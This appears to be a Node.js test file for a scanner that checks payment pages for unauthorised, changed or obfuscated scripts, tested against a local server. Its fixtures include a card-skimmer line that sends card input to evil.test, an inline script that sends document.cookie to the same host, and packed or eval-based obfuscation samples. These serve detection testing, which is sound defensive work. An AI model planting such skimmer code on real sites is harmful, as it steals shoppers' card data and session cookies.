import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { SecurityScanner } from '../src/engine.mjs';
import { checkScriptInventory, recordScriptInventory, obfuscationSignature, scriptsIn, digestOf } from '../src/checks-scripts.mjs';

const APP_JS = 'function total(a,b){return a+b}document.querySelector("form").addEventListener("submit",()=>{});';
const SKIMMER = 'document.querySelector("#card").addEventListener("change",e=>fetch("https://evil.test/c?n="+e.target.value));';

/** A checkout whose scripts can be swapped: as built, with a changed app.js, or with one more. */
function shop({ appJs = APP_JS, extra = '', inline = 'window.cfg={currency:"GBP"};' } = {}) {
  return (req, res) => {
    if (req.url === '/checkout' || req.url === '/order/7') {
      res.writeHead(200, { 'content-type': 'text/html' });
      return res.end(`<html><script>${inline}</script><script src="/static/app.js"></script>${extra}
        <script type="application/ld+json">{"@type":"Product"}</script>
        <form method=post><input name="cardNumber" autocomplete="cc-number"></form></html>`);
    }
    if (req.url === '/static/app.js') { res.writeHead(200, { 'content-type': 'text/javascript' }); return res.end(appJs); }
    if (req.url === '/static/tag.js') { res.writeHead(200, { 'content-type': 'text/javascript' }); return res.end(SKIMMER); }
    res.writeHead(404); res.end();
  };
}
function serve(handler) {
  return new Promise(resolve => { const server = http.createServer(handler); server.listen(0, '127.0.0.1', () => resolve({ server, base: `http://127.0.0.1:${server.address().port}` })); });
}
const scanner = () => new SecurityScanner({ profile: 'deep', scope: { enabled: true, allowedDomains: ['127.0.0.1'], allowedApiDomains: ['127.0.0.1'], allowActiveTesting: true, authorizationNote: 'A local server started by this test.' } });

async function recordFrom(options) {
  const lab = await serve(shop(options));
  try { return (await recordScriptInventory(scanner(), [`${lab.base}/checkout`])).map(e => ({ ...e, script: e.script.replace(lab.base, 'BASE') })); } finally { lab.server.close(); }
}
async function checkAgainst(inventoryWithBase, options) {
  const lab = await serve(shop(options));
  const inventory = inventoryWithBase?.map(e => ({ ...e, script: e.script.replace('BASE', lab.base) }));
  try { return await checkScriptInventory(scanner(), `${lab.base}/checkout`, { inventory }); } finally { lab.server.close(); }
}

test('the build it was recorded from matches its own inventory; the JSON-LD block is not a script', async () => {
  const inventory = await recordFrom({});
  assert.equal(inventory.length, 2);
  const r = await checkAgainst(inventory, {});
  assert.deepEqual(r.findings, []);
  assert.match(r.detail, /all 2 scripts on a payment page match the inventory/);
});

test('a skimmer added to the payment page is a script nobody authorised', async () => {
  const inventory = await recordFrom({});
  const r = await checkAgainst(inventory, { extra: '<script src="/static/tag.js"></script>' });
  assert.deepEqual(r.findings.map(f => f.category), ['UnauthorisedScript']);
  assert.match(r.findings[0].parameter, /\/static\/tag\.js$/);
  // A card field on the page makes it a payment page, which is what raises the impact.
  assert.equal(r.findings[0].severityFactors.impact, 'severe');
  assert.equal(r.findings[0].severityFactors.affectedData, 'credentials');
});

test('the same address serving different code is a changed script, not an unknown one', async () => {
  const inventory = await recordFrom({});
  const r = await checkAgainst(inventory, { appJs: APP_JS + SKIMMER });
  assert.deepEqual(r.findings.map(f => f.category), ['ChangedScript']);
  assert.match(r.findings[0].description, /lists as sha256-.* What it served now digests to sha256-/);
});

test('a changed inline script is unauthorised, and an inventory for another page does not cover this one', async () => {
  const inventory = await recordFrom({});
  const r = await checkAgainst(inventory, { inline: 'window.cfg={currency:"GBP"};new Image().src="//evil.test/"+document.cookie;' });
  assert.deepEqual(r.findings.map(f => f.category), ['UnauthorisedScript']);
  const elsewhere = await checkAgainst(inventory.map(e => ({ ...e, page: '/basket' })), {});
  assert.equal(elsewhere.findings.length, 2);
});

test('with no inventory, the scripts are listed for review and nothing is claimed', async () => {
  const r = await checkAgainst(null, {});
  assert.equal(r.inconclusive, true);
  assert.equal(r.scripts.length, 2);
  assert.match(r.reason, /on a payment page/);
});

test('a packed script is reported with no inventory at all', async () => {
  const packed = "eval(function(p,a,c,k,e,d){e=function(c){return c};return p}('0 1',2,2,'var|x'.split('|'),0,{}))";
  const r = await checkAgainst(null, { extra: `<script>${packed}</script>` });
  assert.deepEqual(r.findings.map(f => f.category), ['ObfuscatedScript']);
});

test('obfuscation means a strong signature: minified code and a webpack development build are neither', () => {
  assert.match(obfuscationSignature('eval(atob("YWxlcnQoMSk="))'), /decoded and executed/);
  assert.match(obfuscationSignature('new Function(String.fromCharCode(97,108))()'), /decoded and executed/);
  const hex = `var s="${'\\x61'.repeat(200)}";setTimeout(s)`;
  assert.match(obfuscationSignature(hex), /hex escapes/);
  assert.equal(obfuscationSignature('!function(e){var t={};function n(r){return t[r]}n.m=e}([function(e,t){e.exports=1}]);'), null);
  assert.equal(obfuscationSignature(`eval("${'\\x61'.repeat(200)} //# sourceURL=webpack://app/./src/index.js")`), null);
  assert.equal(obfuscationSignature('const d = atob(token); eval_count++;'), null);
});

test('scripts are read by address and by content; data blocks are skipped', () => {
  const s = scriptsIn('<script src="a.js"></script><script type="module">x()</script><script type="text/template"><b></b></script><script> </script>', 'http://a.test/p/');
  assert.deepEqual(s.map(x => x.kind === 'external' ? x.src : x.content), ['http://a.test/p/a.js', 'x()']);
  assert.match(digestOf('x'), /^sha256-[A-Za-z0-9+/]+=*$/);
});

test('a page is a payment page by its card field, whatever its address says', async () => {
  const lab = await serve(shop({}));
  try {
    const r = await checkScriptInventory(scanner(), `${lab.base}/order/7`, { inventory: [] });
    assert.ok(r.findings.length > 0);
    assert.ok(r.findings.every(f => f.severityFactors.impact === 'severe'), 'cc-number on /order/7 makes it a payment page');
  } finally { lab.server.close(); }
});

test('hex escapes with nothing that executes text are data, not obfuscation', () => {
  assert.equal(obfuscationSignature(`const glyphs="${'\\x41'.repeat(200)}";export default glyphs;`), null);
});

test('a script loaded by many pages is fetched once per scan', async () => {
  let fetched = 0;
  const lab = await serve((req, res) => {
    if (req.url.startsWith('/p')) { res.writeHead(200, { 'content-type': 'text/html' }); return res.end('<script src="/static/app.js"></script>'); }
    fetched++; res.writeHead(200, { 'content-type': 'text/javascript' }); res.end(APP_JS);
  });
  try {
    const s = scanner();
    for (const p of ['/p1', '/p2', '/p3']) await checkScriptInventory(s, `${lab.base}${p}`, { inventory: [] });
    assert.equal(fetched, 1);
  } finally { lab.server.close(); }
});
